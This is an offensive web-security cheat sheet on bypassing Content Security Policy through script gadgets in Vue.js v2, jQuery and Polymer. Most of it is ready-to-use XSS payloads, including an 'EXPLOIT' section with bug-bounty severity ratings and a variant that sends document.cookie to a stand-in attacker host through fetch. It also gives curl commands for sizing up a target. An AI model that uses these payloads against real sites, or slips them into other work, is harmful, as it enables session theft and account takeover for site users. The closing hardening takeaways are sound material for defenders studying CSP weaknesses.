# Framework Script Gadget CSP Bypass

## Overview

JS frameworks (Vue.js, jQuery, Polymer, AngularJS) expose unintended code exec paths — **script gadgets** — triggered via HTML injection w/o inline `<script>`. Attacker piggybacks on framework trust: CSP whitelists script by nonce/hash/domain; trusted script reads attacker-controlled HTML attrs and passes to eval sink.

Three families: Vue.js v2 `slot-scope` expression injection, jQuery selector-to-script, Polymer `dom-module` template registration.

---

## Indicators of Vulnerability

- Page loads framework (Vue.js v2, jQuery, Polymer, AngularJS) from CSP-allowed domain
- CSP contains `unsafe-eval` — required for Vue/Angular template compilation + jQuery script exec
- CSP contains `strict-dynamic` — vulnerable to transitive trust (Polymer gadgets)
- HTML injection point exists

---

## Variant 1: Vue.js v2 slot-scope Gadget

Vue v2 `slot-scope` compiled at runtime as JS function arg expression. Compiled code wraps each in `function({{ VALUE }}) { ... }`. Bypasses CSP — Vue itself trusted, performing eval-equivalent (`unsafe-eval` required).

**CSP req:** `unsafe-eval` | **Vue version:** v2 only

```html
</title><div id="app"><p slot-scope="){}}])-_c.constructor.constructor('alert(origin)')()})};//"></div>
```

Breakdown:
- `</title>` — close enclosing tag
- `<div id="app">` — Vue mount point
- `)` — close fn arg list
- `-_c.constructor.constructor('alert(origin)')()` — reaches `Function` via `_c` (Vue's `createElement`)
- `})};//` — close Vue closures + comment trailing code

```html
<!-- Cookie exfil variant -->
</title><div id="app"><p slot-scope="){}}])-_c.constructor.constructor('fetch(\"https://attacker.example.com/?c=\"+document.cookie)')()})};//"></div>
```

```bash
curl -s https://target.example.com/ | grep -i "vue\.\(min\.\)\?js"
curl -sI https://target.example.com/ | grep -i content-security-policy
# Look for: script-src 'unsafe-eval' ... 'strict-dynamic'
```

---

## Variant 2: jQuery srcdoc Iframe Gadget

jQuery `$()` selector: arg starting w/ `<` → parses as HTML, creates DOM elements. `srcdoc` iframe creates fresh browsing context → scripts exec normally.

**CSP req:** `unsafe-eval`

```
# Direct jQuery selector injection
burpdomxss input[value='">\<script>alert(1)//>\"']
```

```
# srcdoc iframe gadget
input[value='">\<iframe srcdoc=
  &lt;script/src=https://static.target.example.com/js/jquery-2.2.4.min.js&gt;&lt;/script&gt;
  &lt;script/src=https://static.target.example.com/js/youtube.js&gt;&lt;/script&gt;
  <div/class=youtube-player data-id=&apos;&amp;quot;&gt;&lt;script&gt;alert(document.domain)//&apos;&gt;
>\"']
```

---

## Variant 3: Polymer dom-module Template Gadget

Polymer `<dom-module>` defines custom HTML elements. Attacker injects `<dom-module>` overriding existing component template w/ `<script>` inside `<template>` → Polymer inserts script into DOM on render.

Under `strict-dynamic`, Polymer template stamping by trusted (nonced) code → dynamically inserted `<script>` inherits transitive trust. **Bypasses any CSP using `strict-dynamic` w/ Polymer.**

```latex
% Step 1: Confirm MathJax tags bypass HTML sanitizer
$\frac{1}{2}$

% Step 2: Confirm HTML injection via \unicode{} macro
$\unicode{<img src=1 onerror=alert(1)>}$

% Step 3: Full CSP bypass via Polymer dom-module
$\unicode{</math><dom-module id=colab-dialog-impl><template><script>alert(document.domain)</script></template></dom-module><colab-dialog-impl>}$
```

---

## Validation

```bash
curl -sI https://target.example.com/ | grep -i content-security-policy
curl -s https://target.example.com/ | grep -iE "(vue|jquery|polymer|webcomponents)\.(min\.)?js"
```

**EXPLOIT:**
```html
<!-- Vue.js -->
</title><div id="app"><p slot-scope="){}}])-_c.constructor.constructor('alert(origin)')()})};//"></div>

<!-- jQuery srcdoc -->
input[value='">\<iframe srcdoc=&lt;script/src=https://static.target.example.com/js/jquery.min.js&gt;&lt;/script&gt;&lt;script&gt;alert(document.domain)&lt;/script&gt;>\"']

<!-- Polymer -->
$\unicode{</math><dom-module id=TARGET-COMPONENT-NAME><template><script>alert(document.domain)</script></template></dom-module><TARGET-COMPONENT-NAME>}$
```

**Severity: P2** (stored) / **P3** (reflected).

---

## Key Takeaways

- Framework trust = CSP trust. Any framework reading attacker-controlled HTML attrs + passing to exec sink bypasses CSP.
- `unsafe-eval` enables jQuery + Vue gadgets.
- `strict-dynamic` + Polymer = transitive trust bypass.
- `srcdoc` iframes exec scripts; `innerHTML` doesn't.
- Allowlist CSP weaker than nonce/hash-only.
